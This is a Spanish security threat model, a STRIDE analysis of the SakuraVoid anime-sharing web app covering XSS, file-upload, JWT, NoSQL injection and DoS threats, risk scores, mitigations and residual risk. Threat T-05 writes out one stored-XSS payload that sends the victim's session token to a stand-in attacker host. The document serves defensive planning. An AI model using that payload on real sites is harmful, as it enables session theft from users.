# Modelado de amenazas — SakuraVoid

| Campo | Valor |
|-------|-------|
| Sistema analizado | SakuraVoid, versión del commit `c13209f` ("Version para tests") con la limpieza de la fase 1 |
| Metodología | STRIDE por elemento sobre un diagrama de flujo de datos (DFD) |
| Valoración del riesgo | Probabilidad × Impacto, basada en la OWASP Risk Rating Methodology |
| Documentos base | [Requerimientos](../01-requerimientos/requerimientos.md) · [Arquitectura](../01-requerimientos/arquitectura.md) |
| Fecha | Noviembre 2026 |

## 1. Objetivo y alcance

El objetivo es identificar qué puede salir mal en SakuraVoid desde el punto de vista de seguridad, qué tan grave sería y cómo lo vamos a mitigar. Para eso respondemos las cuatro preguntas del *Threat Modeling Manifesto*:

1. **¿Qué estamos construyendo?** → Secciones 2 a 4 (activos, actores y DFD).
2. **¿Qué puede salir mal?** → Secciones 5 y 6 (STRIDE y catálogo de amenazas).
3. **¿Qué vamos a hacer al respecto?** → Sección 8 (plan de mitigación).
4. **¿Hicimos un buen trabajo?** → Sección 9 (verificación en las fases de pruebas y correcciones).

**Dentro del alcance:** frontend, API Express, subida y entrega de archivos, autenticación con JWT, conexión con MongoDB Atlas y dependencias de terceros.

**Fuera del alcance:** la infraestructura interna de MongoDB Atlas, la seguridad del sistema operativo del servidor y los ataques físicos.

### Supuestos

- La aplicación corre en un solo servidor Node.js. En producción estaría detrás de HTTPS (RS-22).
- Cualquier persona puede crear una cuenta, así que un atacante **siempre** puede tener una cuenta válida.
- No conocemos la configuración de red de MongoDB Atlas. Asumimos el peor caso razonable: acceso permitido desde cualquier IP con usuario y contraseña.

## 2. Activos

| ID | Activo | Por qué importa |
|----|--------|-----------------|
| A1 | Credenciales de usuarios (hash de contraseñas) | Si se filtran, permiten ataques de diccionario y reutilización en otros sitios. |
| A2 | Tokens JWT de sesión | Quien tenga un token actúa como ese usuario durante una hora. |
| A3 | Datos personales (nombre, correo, seguidores) | Su exposición permite *phishing* y enumeración de cuentas. |
| A4 | Contenido subido (animes, episodios, imágenes, videos) | Es el valor principal de la plataforma; su borrado o alteración afecta a los creadores. |
| A5 | Secretos del servidor (`JWT_SECRET`, `MONGO_URI`) | `JWT_SECRET` permite falsificar sesiones de cualquier usuario; `MONGO_URI` da acceso total a la base de datos. |
| A6 | Disponibilidad del servicio (CPU, memoria, disco) | Si se agota el disco o la CPU, nadie puede usar la plataforma. |
| A7 | Integridad del código y de las dependencias | Una dependencia o un script de CDN comprometido ejecuta código del atacante. |

## 3. Actores de amenaza

| Actor | Capacidades | Motivación |
|-------|-------------|------------|
| Visitante anónimo | Envía peticiones HTTP a cualquier ruta pública. | Curiosidad, recolección de correos, vandalismo. |
| Usuario registrado malicioso | Todo lo anterior, más un token válido y la posibilidad de subir contenido. | Robar cuentas, borrar o alterar contenido ajeno, dañar la plataforma. |
| Atacante automatizado (bots) | Miles de peticiones por minuto, listas de contraseñas filtradas. | *Credential stuffing*, creación masiva de cuentas, denegación de servicio. |
| Tercero comprometido | Control sobre un paquete de npm o un CDN. | Ataque a la cadena de suministro. |

## 4. Diagrama de flujo de datos (DFD)

Las líneas punteadas de cada recuadro marcan las **fronteras de confianza** (FC) definidas en la [arquitectura](../01-requerimientos/arquitectura.md#7-fronteras-de-confianza).

```mermaid
flowchart LR
    U(["E1 · Usuario / atacante"])
    CDN(["E2 · CDNs de terceros"])

    subgraph FC1["FC-1 · Navegador (no confiable)"]
        P1["P1 · Frontend JS"]
        DS1[("DS1 · sessionStorage")]
    end

    subgraph FC2["Servidor Node.js (confiable)"]
        P2["P2 · Autenticación<br/>login + requireAuth"]
        P3["P3 · API de negocio<br/>usuarios, animes, episodios"]
        P4["P4 · Subida de archivos<br/>Multer"]
        P5["P5 · Servidor estático<br/>express.static"]
        DS3[("DS3 · Disco<br/>imgs / videos")]
    end

    subgraph FC3["MongoDB Atlas"]
        DS2[("DS2 · Base de datos")]
    end

    U -- "DF1 credenciales, formularios" --> P1
    CDN -- "DF2 scripts y estilos" --> P1
    P1 <-- "DF3 token JWT" --> DS1
    P1 -- "DF4 login: correo + contraseña" --> P2
    P2 -- "DF5 JWT" --> P1
    P1 -- "DF6 JSON + Bearer" --> P3
    P1 -- "DF7 multipart + Bearer" --> P4
    P4 -- "DF8 archivo" --> DS3
    P2 & P3 -- "DF9 consultas" --> DS2
    DS3 -- "DF10 archivos" --> P5
    P5 -- "DF11 HTML, imágenes, videos" --> P1
    P3 -- "DF12 datos JSON de otros usuarios" --> P1
```

### Elementos del DFD

| ID | Elemento | Tipo |
|----|----------|------|
| E1 | Usuario / atacante | Entidad externa |
| E2 | CDNs (jsDelivr, Font Awesome) | Entidad externa |
| P1 | Frontend JavaScript en el navegador | Proceso |
| P2 | Autenticación (`/users/login`, `requireAuth`) | Proceso |
| P3 | API de negocio (controladores) | Proceso |
| P4 | Subida de archivos (Multer) | Proceso |
| P5 | Servidor de archivos estáticos | Proceso |
| DS1 | `sessionStorage` del navegador | Almacén de datos |
| DS2 | MongoDB Atlas | Almacén de datos |
| DS3 | Disco local (`libs/storage`) | Almacén de datos |

## 5. STRIDE por elemento

STRIDE agrupa las amenazas en seis categorías: **S**poofing (suplantación), **T**ampering (manipulación), **R**epudiation (repudio), **I**nformation disclosure (divulgación de información), **D**enial of service (denegación de servicio) y **E**levation of privilege (elevación de privilegios).

La tabla indica qué categorías aplican a cada elemento y qué amenazas del catálogo (sección 6) se encontraron.

| Elemento | S | T | R | I | D | E | Amenazas |
|----------|---|---|---|---|---|---|----------|
| E1 Usuario | ● | | ● | | | | T-01, T-04, T-12, T-19 |
| E2 CDNs | ● | ● | | | | | T-10 |
| P1 Frontend | ● | ● | | ● | | ● | T-03, T-05, T-21 |
| P2 Autenticación | ● | ● | ● | ● | ● | ● | T-01, T-02, T-12, T-18, T-20 |
| P3 API de negocio | ● | ● | ● | ● | ● | ● | T-07, T-08, T-09, T-13, T-14, T-15 |
| P4 Subida de archivos | | ● | | | ● | ● | T-06, T-17 |
| P5 Servidor estático | | ● | | ● | | ● | T-06, T-16, T-21 |
| DS1 sessionStorage | | ● | | ● | | | T-03 |
| DS2 MongoDB | | ● | ● | ● | ● | | T-07, T-22 |
| DS3 Disco | | ● | | ● | ● | | T-16, T-17 |
| Dependencias (transversal) | | ● | | | ● | ● | T-11 |

## 6. Catálogo de amenazas

### 6.1 Escala de riesgo

| Nivel | Probabilidad | Impacto |
|-------|--------------|---------|
| 1 · Baja | Requiere condiciones poco comunes, conocimiento interno o mucha suerte. | Afecta poco: un dato menor o un solo usuario sin consecuencias graves. |
| 2 · Media | Requiere una cuenta o algo de preparación, pero las herramientas son públicas. | Afecta a varios usuarios o expone datos personales. |
| 3 · Alta | Cualquier persona puede hacerlo con un navegador o un script simple. | Toma de cuentas, ejecución de código en otros usuarios, pérdida de contenido o caída del servicio. |

**Riesgo = Probabilidad × Impacto:** 1–2 **Bajo** · 3–4 **Medio** · 6 **Alto** · 9 **Crítico**.

### 6.2 Amenazas identificadas

#### Suplantación (Spoofing)

**T-01 · Fuerza bruta y *credential stuffing* en el inicio de sesión**
- **Elemento:** P2 · **Activo:** A1, A2 · **Requerimiento:** RS-03
- **Escenario:** un bot prueba miles de contraseñas comunes o filtradas contra `POST /users/login`. No hay límite de intentos ni bloqueo temporal, así que puede seguir indefinidamente.
- **Controles actuales:** mensaje genérico de error (RS-04) y hash scrypt, que hace cada intento algo más lento.
- **Riesgo:** Probabilidad 3 × Impacto 2 = **6 · Alto**
- **Mitigación propuesta:** limitar intentos con `express-rate-limit` (por ejemplo, 5 intentos fallidos cada 15 minutos por IP y correo), registrar los intentos fallidos (T-12) y responder con `429 Too Many Requests`.

**T-02 · Falsificación de tokens JWT con un secreto débil**
- **Elemento:** P2 · **Activo:** A2, A5 · **Requerimiento:** RS-05
- **Escenario:** si alguien configura `JWT_SECRET` con un valor corto como `secreto123`, un atacante puede tomar un token propio y adivinar el secreto sin conexión con herramientas como `hashcat`. Con el secreto puede firmar tokens con el `id` de cualquier usuario.
- **Controles actuales:** el servidor no arranca sin `JWT_SECRET`, pero no revisa su longitud. Tampoco se fija el algoritmo al verificar el token.
- **Riesgo:** 1 × 3 = **3 · Medio**
- **Mitigación propuesta:** exigir al iniciar un secreto de al menos 32 bytes, fijar `algorithms: ['HS256']` en `jwt.verify` y documentar cómo generar un secreto aleatorio (ya está en `.env.example`).

**T-03 · Robo del token de sesión mediante XSS**
- **Elemento:** P1, DS1 · **Activo:** A2 · **Requerimiento:** RS-06, RS-12
- **Escenario:** el token vive en `sessionStorage`, al que puede acceder cualquier script de la página. Si un atacante logra inyectar JavaScript (T-05 o T-06), puede leer `sessionStorage.token` y enviarlo a su servidor.
- **Controles actuales:** el token expira en 1 hora y se borra al cerrar la pestaña.
- **Riesgo:** 3 × 3 = **9 · Crítico** (depende directamente de T-05 y T-06)
- **Mitigación propuesta:** eliminar las causas de XSS (T-05, T-06) y agregar una Content-Security-Policy restrictiva. Como mejora adicional, mover el token a una cookie `HttpOnly`, `Secure` y `SameSite=Strict`.

**T-04 · Enumeración de usuarios**
- **Elemento:** E1, P3 · **Activo:** A3 · **Requerimiento:** RS-09
- **Escenario:** `GET /users` devuelve la lista completa de usuarios con nombre y correo, sin pedir sesión. Además, el registro responde "El correo ya está registrado", lo que confirma si una cuenta existe. Con esa lista un atacante prepara *phishing* o alimenta T-01.
- **Controles actuales:** ninguno.
- **Riesgo:** 3 × 1 = **3 · Medio** (el impacto de la exposición de correos se evalúa aparte en T-13)
- **Mitigación propuesta:** quitar el correo de las respuestas públicas (T-13), exigir sesión para listar usuarios o reemplazar la lista por una búsqueda paginada que solo devuelva `id` y `name`, y aplicar límite de peticiones al registro (T-19).

#### Manipulación (Tampering)

**T-05 · XSS almacenado en títulos, descripciones y nombres**
- **Elemento:** P1, P3 · **Activo:** A2, A4 · **Requerimiento:** RS-12
- **Escenario:** un usuario crea un anime con el título `<img src=x onerror="fetch('https://atacante.com/?t='+sessionStorage.token)">`. El frontend inserta el título con `innerHTML` en el inicio, el carrusel, el buscador y el perfil (`anime_controller.js`, `anime_view_controller.js`, `search_controller.js`, `user_controller.js`). Cada persona que abre la página ejecuta el código y entrega su token.
- **Controles actuales:** el servidor limita la longitud del título (150) y de la descripción (5,000), pero no filtra HTML.
- **Riesgo:** 3 × 3 = **9 · Crítico**
- **Mitigación propuesta:** construir el DOM con `textContent` y `setAttribute` en lugar de `innerHTML`, o escapar todo dato de usuario con una función común. Reforzar con CSP sin `unsafe-inline` (T-21).

**T-06 · Subida de un archivo HTML o SVG disfrazado de imagen (XSS en el mismo origen)**
- **Elemento:** P4, P5, DS3 · **Activo:** A2, A4 · **Requerimiento:** RS-14, RS-15, RS-16
- **Escenario:** el filtro de Multer solo revisa el `mimetype` que declara el navegador, y el nombre guardado conserva la extensión original. Un atacante envía `pagina.html` declarándola como `image/png`. El archivo se guarda como `/storage/imgs/<marca>-pagina.html` y `express.static` lo entrega como `text/html` **desde el mismo origen** que la aplicación. Su JavaScript corre con los mismos permisos que SakuraVoid. Lo mismo pasa con un SVG legítimo (`image/svg+xml`) que contenga `<script>`.
- **Controles actuales:** límite de tamaño y nombre con marca de tiempo. Busboy (la librería que usa Multer) elimina las rutas del nombre, así que **no** hay *path traversal*.
- **Riesgo:** 3 × 3 = **9 · Crítico**
- **Mitigación propuesta:** validar el contenido real con *magic bytes* (por ejemplo, con la librería `file-type`); aceptar solo JPEG, PNG y WebP para imágenes y MP4 y WebM para videos; generar el nombre con un UUID y la extensión del tipo detectado; servir `/storage` con `X-Content-Type-Options: nosniff` y una CSP `sandbox`.

**T-07 · Inyección NoSQL con operadores de MongoDB**
- **Elemento:** P3, DS2 · **Activo:** A1, A3 · **Requerimiento:** RS-11
- **Escenario:** un atacante envía objetos como `{"$ne": null}` en lugar de cadenas, para alterar el significado de una consulta.
- **Controles actuales:** el login verifica que correo y contraseña sean cadenas, y Mongoose convierte los IDs a `ObjectId` (si no puede, lanza un error en lugar de ejecutar la consulta).
- **Riesgo:** 1 × 2 = **2 · Bajo**
- **Mitigación propuesta:** activar `mongoose.set('sanitizeFilter', true)` como defensa en profundidad y validar tipos en todas las rutas (T-09).

**T-08 · Modificación o borrado de contenido ajeno (IDOR)**
- **Elemento:** P3 · **Activo:** A4 · **Requerimiento:** RS-08
- **Escenario:** un usuario cambia el ID en `PUT /animes/:id` o `DELETE /episodes/:id` para modificar contenido de otra persona.
- **Controles actuales:** **sí existe** la verificación de propietario en el servidor para animes y episodios.
- **Riesgo:** 1 × 3 = **3 · Medio** (riesgo residual; el control existe pero no tiene pruebas automatizadas que eviten que se rompa en el futuro)
- **Mitigación propuesta:** agregar pruebas automatizadas de autorización que corran en el pipeline.

**T-09 · Datos inválidos en episodios, favoritos y seguidores**
- **Elemento:** P3 · **Activo:** A4, A6 · **Requerimiento:** RS-10
- **Escenario:** `POST /episodes` acepta cualquier título y `number`, y `PATCH /users/favoritos` acepta cualquier `animeId`, incluso uno que no existe. Esto provoca errores 500 o deja datos inconsistentes.
- **Controles actuales:** solo los que trae Mongoose por defecto.
- **Riesgo:** 2 × 1 = **2 · Bajo**
- **Mitigación propuesta:** validar tipos, longitudes y que el `ObjectId` exista, igual que ya se hace en el controlador de animes.

**T-10 · Script comprometido en un CDN de terceros**
- **Elemento:** E2, P1 · **Activo:** A2, A7 · **Requerimiento:** —
- **Escenario:** dotLottie se carga desde jsDelivr **sin versión fija** (`/+esm` siempre trae la última) y el kit de Font Awesome no tiene Subresource Integrity. Si el paquete o el kit se comprometen, el código del atacante corre en SakuraVoid.
- **Controles actuales:** Bootstrap y Popper sí usan SRI.
- **Riesgo:** 1 × 3 = **3 · Medio**
- **Mitigación propuesta:** fijar la versión de dotLottie con SRI (o servirlo localmente), reemplazar el kit de Font Awesome por su CSS con SRI, y limitar los orígenes permitidos con CSP.

**T-11 · Dependencias con vulnerabilidades conocidas**
- **Elemento:** transversal · **Activo:** A6, A7 · **Requerimiento:** RS-23
- **Escenario:** `npm audit` reporta 9 vulnerabilidades: 2 críticas (`mongoose`, `proxy-addr`), 6 altas (entre ellas `path-to-regexp` y `body-parser`, con riesgo de ReDoS y DoS, y `jws`) y 1 moderada (`qs`). Algunas se pueden explotar enviando peticiones manipuladas a la API.
- **Controles actuales:** ninguno.
- **Riesgo:** 2 × 3 = **6 · Alto**
- **Mitigación propuesta:** actualizar las dependencias, activar Dependabot y bloquear en el pipeline las vulnerabilidades altas y críticas (SCA).

#### Repudio (Repudiation)

**T-12 · Falta de registro de eventos de seguridad**
- **Elemento:** P2, P3 · **Activo:** A4 · **Requerimiento:** RS-21
- **Escenario:** si un usuario borra contenido o alguien hace miles de intentos de inicio de sesión, no queda registro de quién, cuándo ni desde dónde. No hay forma de investigar un incidente ni de detectar un ataque en curso.
- **Controles actuales:** solo `console.log`/`console.error` sin estructura.
- **Riesgo:** 2 × 2 = **4 · Medio**
- **Mitigación propuesta:** usar un logger estructurado (por ejemplo, `pino`) que registre inicios de sesión exitosos y fallidos, cambios de perfil y borrado de contenido, con usuario, IP y fecha, **sin** contraseñas, hashes ni tokens.

#### Divulgación de información (Information disclosure)

**T-13 · Exposición de correos electrónicos**
- **Elemento:** P3 · **Activo:** A3 · **Requerimiento:** RS-09
- **Escenario:** `GET /users` devuelve el correo de todos los usuarios y `GET /animes` incluye el correo de quien subió cada anime (`populate('uploadedBy', 'name email')`). Ninguna de las dos rutas exige sesión.
- **Controles actuales:** la contraseña sí se excluye (`select('-password')`).
- **Riesgo:** 3 × 2 = **6 · Alto**
- **Mitigación propuesta:** devolver solo `_id` y `name` en las respuestas públicas, y mostrar el correo solo al dueño de la cuenta.

**T-14 · Detalles internos en las respuestas de error**
- **Elemento:** P3 · **Activo:** A5 · **Requerimiento:** RS-20
- **Escenario:** los controladores de episodios responden `{ message, error }` con el objeto de error completo de Mongoose, que puede revelar nombres de colecciones, campos y validaciones.
- **Controles actuales:** el manejador global y los demás controladores responden con mensajes genéricos.
- **Riesgo:** 2 × 1 = **2 · Bajo**
- **Mitigación propuesta:** responder solo con un mensaje genérico y dejar el detalle en el log del servidor.

**T-15 · Datos sensibles en los logs**
- **Elemento:** P3 · **Activo:** A1 · **Requerimiento:** RS-21
- **Escenario:** `createEpisode` imprime `req.user` completo, que incluye el **hash de la contraseña**, el correo y las listas del usuario. Cualquiera con acceso a los logs (hosting, consola compartida) obtiene esos datos.
- **Controles actuales:** ninguno.
- **Riesgo:** 2 × 2 = **4 · Medio**
- **Mitigación propuesta:** eliminar los `console.log` de depuración y usar el logger estructurado de T-12, con una lista de campos que nunca se registran.

**T-16 · Archivos huérfanos accesibles después de borrar contenido**
- **Elemento:** P5, DS3 · **Activo:** A4 · **Requerimiento:** RS-17
- **Escenario:** al borrar un anime, un episodio o una cuenta, los archivos siguen en disco y en su URL pública. Un creador que borró su video cree que ya no está disponible, pero cualquiera con el enlace lo sigue viendo.
- **Controles actuales:** solo se borra la imagen anterior al editar un anime.
- **Riesgo:** 2 × 1 = **2 · Bajo**
- **Mitigación propuesta:** borrar los archivos de disco al eliminar o reemplazar contenido, y al eliminar una cuenta borrar en cascada sus animes, episodios y archivos.

#### Denegación de servicio (Denial of service)

**T-17 · Agotamiento del disco con subidas masivas**
- **Elemento:** P4, DS3 · **Activo:** A6 · **Requerimiento:** RS-13, RS-17
- **Escenario:** cualquier usuario puede subir videos de 100 MB sin límite de cantidad. Además, **Multer guarda el archivo antes de que se verifique al propietario**, así que un atacante puede enviar episodios a animes ajenos: recibe un 403, pero el archivo se queda en disco. Con un script simple llena el disco y la plataforma deja de funcionar.
- **Controles actuales:** límite de tamaño por archivo.
- **Riesgo:** 2 × 3 = **6 · Alto**
- **Mitigación propuesta:** borrar el archivo cuando la petición falla (403, 404, 400), validar al propietario antes de aceptar el archivo, limitar la cantidad de subidas por usuario y por tiempo, y monitorear el espacio en disco.

**T-18 · Agotamiento de CPU y memoria**
- **Elemento:** P2, transversal · **Activo:** A6 · **Requerimiento:** RS-03, RS-23
- **Escenario:** cada intento de inicio de sesión ejecuta scrypt, que usa unos 16 MB de memoria. Cientos de intentos simultáneos saturan el servidor. Además, las versiones vulnerables de `path-to-regexp`, `body-parser` y `qs` permiten DoS con peticiones manipuladas.
- **Controles actuales:** límite de 100 KB en cuerpos JSON.
- **Riesgo:** 2 × 2 = **4 · Medio**
- **Mitigación propuesta:** límite de peticiones en el login y global (T-01) y actualización de dependencias (T-11).

**T-19 · Creación masiva de cuentas falsas**
- **Elemento:** E1, P3 · **Activo:** A6 · **Requerimiento:** —
- **Escenario:** un bot crea miles de cuentas con `POST /users` para llenar la base de datos o preparar abusos de subida.
- **Controles actuales:** el correo debe ser único.
- **Riesgo:** 2 × 1 = **2 · Bajo**
- **Mitigación propuesta:** limitar los registros por IP y, si es necesario, agregar un CAPTCHA.

#### Elevación de privilegios (Elevation of privilege)

**T-20 · Toma de control permanente de una cuenta**
- **Elemento:** P2, P3 · **Activo:** A1, A2 · **Requerimiento:** RS-05
- **Escenario:** con un token robado (T-03), el atacante llama a `PUT /users/update` y cambia el correo y la contraseña **sin que se le pida la contraseña actual**. Además, los tokens emitidos antes del cambio siguen siendo válidos hasta que expiran. La víctima pierde su cuenta para siempre.
- **Controles actuales:** el token expira en 1 hora.
- **Riesgo:** 2 × 3 = **6 · Alto**
- **Mitigación propuesta:** pedir la contraseña actual para cambiar correo o contraseña, e invalidar los tokens anteriores al cambiar la contraseña (por ejemplo, con un campo `passwordChangedAt` que `requireAuth` compare con la fecha de emisión del token).

**T-21 · Cabeceras de seguridad ausentes (clickjacking, *MIME sniffing*, sin CSP)**
- **Elemento:** P1, P5 · **Activo:** A2, A4 · **Requerimiento:** RS-16, RS-19
- **Escenario:** sin `X-Frame-Options` o `frame-ancestors`, otro sitio puede cargar SakuraVoid dentro de un `iframe` invisible y engañar al usuario para que haga clic en "Eliminar cuenta". Sin CSP, cualquier XSS (T-05, T-06) se ejecuta sin restricciones.
- **Controles actuales:** solo se desactiva `X-Powered-By`.
- **Riesgo:** 2 × 2 = **4 · Medio**
- **Mitigación propuesta:** usar `helmet` con una CSP que permita solo los orígenes necesarios (propio, jsDelivr, Font Awesome), `frame-ancestors 'none'`, `nosniff` y `Referrer-Policy`.

**T-22 · Acceso directo a la base de datos**
- **Elemento:** DS2 · **Activo:** A1, A3, A4, A5 · **Requerimiento:** RS-18
- **Escenario:** si `MONGO_URI` se filtra (por ejemplo, en un commit, un log o una captura de pantalla) y Atlas acepta conexiones desde cualquier IP, el atacante obtiene control total de todos los datos.
- **Controles actuales:** `MONGO_URI` viene de una variable de entorno y `.env` está en `.gitignore` desde la fase 1.
- **Riesgo:** 1 × 3 = **3 · Medio**
- **Mitigación propuesta:** restringir el acceso de red de Atlas a las IPs del servidor, usar un usuario de base de datos con permisos solo de lectura y escritura sobre la base de SakuraVoid, buscar secretos en el pipeline (Gitleaks) y rotar las credenciales si alguna vez se expusieron.

## 7. Resumen y matriz de riesgo

| Riesgo | Cantidad | Amenazas |
|--------|----------|----------|
| 🔴 Crítico (9) | 3 | T-03, T-05, T-06 |
| 🟠 Alto (6) | 5 | T-01, T-11, T-13, T-17, T-20 |
| 🟡 Medio (3–4) | 9 | T-02, T-04, T-08, T-10, T-12, T-15, T-18, T-21, T-22 |
| 🟢 Bajo (1–2) | 5 | T-07, T-09, T-14, T-16, T-19 |
| **Total** | **22** | |

```text
               IMPACTO
               1 Bajo        2 Medio              3 Alto
PROBAB.   ┌──────────────┬────────────────────┬────────────────────┐
3 Alta    │ T-04         │ T-01, T-13         │ T-03, T-05, T-06   │
          ├──────────────┼────────────────────┼────────────────────┤
2 Media   │ T-09, T-14,  │ T-12, T-15, T-18,  │ T-11, T-17, T-20   │
          │ T-16, T-19   │ T-21               │                    │
          ├──────────────┼────────────────────┼────────────────────┤
1 Baja    │              │ T-07               │ T-02, T-08, T-10,  │
          │              │                    │ T-22               │
          └──────────────┴────────────────────┴────────────────────┘
```

### Árbol de ataque: tomar el control de la cuenta de otro usuario

Este árbol muestra cómo se encadenan varias amenazas para llegar al objetivo más grave. Las ramas marcadas con **OR** significan que basta con cualquiera de los caminos.

```mermaid
flowchart TD
    G["🎯 Tomar el control de la cuenta de una víctima"]
    G --> O1{"OR"}
    O1 --> A["Obtener su contraseña"]
    O1 --> B["Obtener un token válido"]
    O1 --> C["Falsificar un token"]

    A --> A1["T-01 · Fuerza bruta o credential stuffing<br/>(facilitado por T-04: lista de correos)"]

    B --> O2{"OR"}
    O2 --> B1["T-05 · XSS en título o descripción"]
    O2 --> B2["T-06 · Subir HTML/SVG como imagen"]
    O2 --> B3["T-10 · CDN comprometido"]
    B1 & B2 & B3 --> B4["T-03 · Leer sessionStorage.token"]

    C --> C1["T-02 · Adivinar un JWT_SECRET débil"]

    A1 & B4 & C1 --> P["T-20 · Cambiar correo y contraseña<br/>sin la contraseña actual"]
    P --> R["Cuenta perdida de forma permanente"]
```

El árbol deja claro que **corregir T-05 y T-06 corta los caminos más probables** y que T-20 convierte cualquier robo temporal de sesión en una pérdida permanente.

## 8. Plan de mitigación

Las mitigaciones se agrupan en cambios concretos que se implementarán en la fase de correcciones ([`04-correcciones/`](../04-correcciones/)), ordenados por prioridad según el riesgo que reducen.

| ID | Mitigación | Amenazas | Requerimientos | Prioridad |
|----|-----------|----------|----------------|-----------|
| M-01 | Reemplazar `innerHTML` con datos de usuario por `textContent` o una función de escape común. | T-03, T-05 | RS-12 | 🔴 1 |
| M-02 | Validar archivos por contenido real, lista blanca de tipos sin SVG, nombre generado con UUID y extensión del tipo detectado. | T-06 | RS-14, RS-15 | 🔴 1 |
| M-03 | Agregar `helmet` con CSP, `frame-ancestors 'none'`, `nosniff`, `Referrer-Policy`, y una CSP `sandbox` para `/storage`. | T-03, T-06, T-21 | RS-16, RS-19 | 🔴 1 |
| M-04 | Actualizar dependencias vulnerables y activar Dependabot. | T-11, T-18 | RS-23 | 🟠 2 |
| M-05 | Limitar peticiones: login, registro, subidas y un límite global. | T-01, T-17, T-18, T-19 | RS-03 | 🟠 2 |
| M-06 | Quitar el correo de las respuestas públicas y restringir `GET /users`. | T-04, T-13 | RS-09 | 🟠 2 |
| M-07 | Pedir la contraseña actual para cambios sensibles e invalidar tokens anteriores al cambiar la contraseña. | T-20 | RS-05 | 🟠 2 |
| M-08 | Borrar archivos cuando una subida falla y al eliminar contenido o cuentas (cascada). | T-16, T-17 | RS-17 | 🟠 2 |
| M-09 | Exigir `JWT_SECRET` de al menos 32 bytes y fijar `algorithms: ['HS256']`. | T-02 | RS-05 | 🟡 3 |
| M-10 | Validar tipos, longitudes e IDs en episodios, favoritos y seguidores; activar `sanitizeFilter`. | T-07, T-09 | RS-10, RS-11 | 🟡 3 |
| M-11 | Logger estructurado con eventos de seguridad; eliminar `console.log` de depuración; errores genéricos. | T-12, T-14, T-15 | RS-20, RS-21 | 🟡 3 |
| M-12 | Fijar versión y SRI de scripts de CDN. | T-10 | — | 🟡 3 |
| M-13 | Pruebas automatizadas de autorización y búsqueda de secretos en el pipeline. | T-08, T-22 | RS-08, RS-25 | 🟡 3 (fase de pipeline) |
| M-14 | Configuración de MongoDB Atlas: lista de IPs y usuario con privilegios mínimos. | T-22 | RS-18 | 🟢 4 (fuera del código, recomendación) |

## 9. Verificación

Cada amenaza se verificará antes y después de corregirla:

| Amenazas | Cómo se confirma | Fase |
|----------|------------------|------|
| T-05, T-06, T-13, T-14, T-21 | DAST con OWASP ZAP y pruebas manuales | [Pruebas de seguridad](../03-pruebas-seguridad/) y [Pentest](../06-pentest/) |
| T-02, T-07, T-09, T-15 | SAST con Semgrep / CodeQL | [Pruebas de seguridad](../03-pruebas-seguridad/) |
| T-11, T-18 | SCA con `npm audit` | [Pruebas de seguridad](../03-pruebas-seguridad/) |
| T-22 | Búsqueda de secretos con Gitleaks | [Pipeline](../05-pipeline/) |
| T-01, T-17, T-19, T-20 | Pruebas manuales y scripts de carga | [Pentest](../06-pentest/) |
| T-08 | Pruebas automatizadas de autorización | [Pipeline](../05-pipeline/) |

Al terminar la fase de correcciones, este documento se actualizará con el riesgo residual de cada amenaza.

## 10. Actualización después de las pruebas de seguridad

Las [pruebas de la línea base](../03-pruebas-seguridad/informe-pruebas.md) cambiaron el modelo en tres puntos:

| Cambio | Detalle |
|--------|---------|
| T-22 sube de **Medio** a **🔴 Crítico** (3 × 3) | Gitleaks encontró usuario y contraseña de MongoDB Atlas y el secreto JWT en el historial público de Git. El escenario de T-22 ya ocurrió. Mitigación urgente: cambiar las credenciales de Atlas y el `JWT_SECRET`, y restringir el acceso de red (M-14 pasa a prioridad 1). |
| Nueva **T-23 · Contraseñas en texto plano heredadas** (🟠 Alto, 2 × 3) | Antes del commit `c13209f` las contraseñas se guardaban sin hash. Los usuarios creados en esa época probablemente siguen así en la base de datos. Mitigación: identificar las cuentas cuya contraseña no empiece con `scrypt$` y forzar su cambio o eliminarlas. |
| Nueva **T-24 · Credenciales en la URL** (🟢 Bajo, 1 × 2) | Los formularios de login y registro no tienen `method="post"`. Si el JavaScript falla, el navegador envía la contraseña en la URL. Mitigación: agregar `method="post"`. |

Con estos cambios el modelo queda con **24 amenazas: 4 críticas, 6 altas, 8 medias y 6 bajas**.

## 11. Riesgo residual después de las correcciones

Después de la [fase de correcciones](../04-correcciones/registro-correcciones.md), el riesgo de cada amenaza queda así:

| Amenaza | Riesgo inicial | Riesgo residual | Motivo |
|---------|---------------|-----------------|--------|
| T-01 Fuerza bruta | 🟠 Alto | 🟢 Bajo | Límite de 10 intentos fallidos por IP y correo. |
| T-02 JWT con secreto débil | 🟡 Medio | 🟢 Bajo | Secreto mínimo de 32 caracteres y algoritmo fijo. |
| T-03 Robo de token por XSS | 🔴 Crítico | 🟢 Bajo | Escape de salida + CSP sin `unsafe-inline`. |
| T-04 Enumeración de usuarios | 🟡 Medio | 🟢 Bajo | Lista de usuarios con sesión, sin correo y paginada; límite de registros. |
| T-05 XSS almacenado | 🔴 Crítico | 🟢 Bajo | Verificado en navegador: 27 ejecuciones → 0. |
| T-06 Archivos HTML/SVG | 🔴 Crítico | 🟢 Bajo | Lista blanca, magic bytes, nombre UUID y CSP sandbox. |
| T-07 Inyección NoSQL | 🟢 Bajo | 🟢 Bajo | `sanitizeFilter` y validación de IDs. |
| T-08 IDOR | 🟡 Medio | 🟡 Medio | Control existente; falta prueba automatizada con base de datos (fase 6). |
| T-09 Datos inválidos | 🟢 Bajo | 🟢 Bajo | Validación en controladores y modelos. |
| T-10 CDN comprometido | 🟡 Medio | 🟢 Bajo | SRI en todos los recursos externos; dotLottie local. |
| T-11 Dependencias | 🟠 Alto | 🟢 Bajo | 0 vulnerabilidades; Dependabot activo. |
| T-12 Sin registro de eventos | 🟡 Medio | 🟢 Bajo | Logger estructurado con eventos de seguridad. |
| T-13 Exposición de correos | 🟠 Alto | 🟢 Bajo | Correo solo para el dueño de la cuenta. |
| T-14 Errores internos | 🟢 Bajo | 🟢 Bajo | Mensajes genéricos. |
| T-15 Datos sensibles en logs | 🟡 Medio | 🟢 Bajo | Logs sin `req.user` y con campos prohibidos. |
| T-16 Archivos huérfanos | 🟢 Bajo | 🟢 Bajo | Borrado en cascada. |
| T-17 Agotamiento de disco | 🟠 Alto | 🟢 Bajo | Borrado al fallar y límite de subidas por usuario. |
| T-18 Agotamiento de CPU | 🟡 Medio | 🟢 Bajo | Límites de peticiones y dependencias actualizadas. |
| T-19 Cuentas masivas | 🟢 Bajo | 🟢 Bajo | Límite de registros por IP. |
| T-20 Toma permanente de cuenta | 🟠 Alto | 🟢 Bajo | Contraseña actual obligatoria e invalidación de tokens. |
| T-21 Cabeceras ausentes | 🟡 Medio | 🟢 Bajo | helmet con CSP; queda `style-src 'unsafe-inline'` como residual aceptado. |
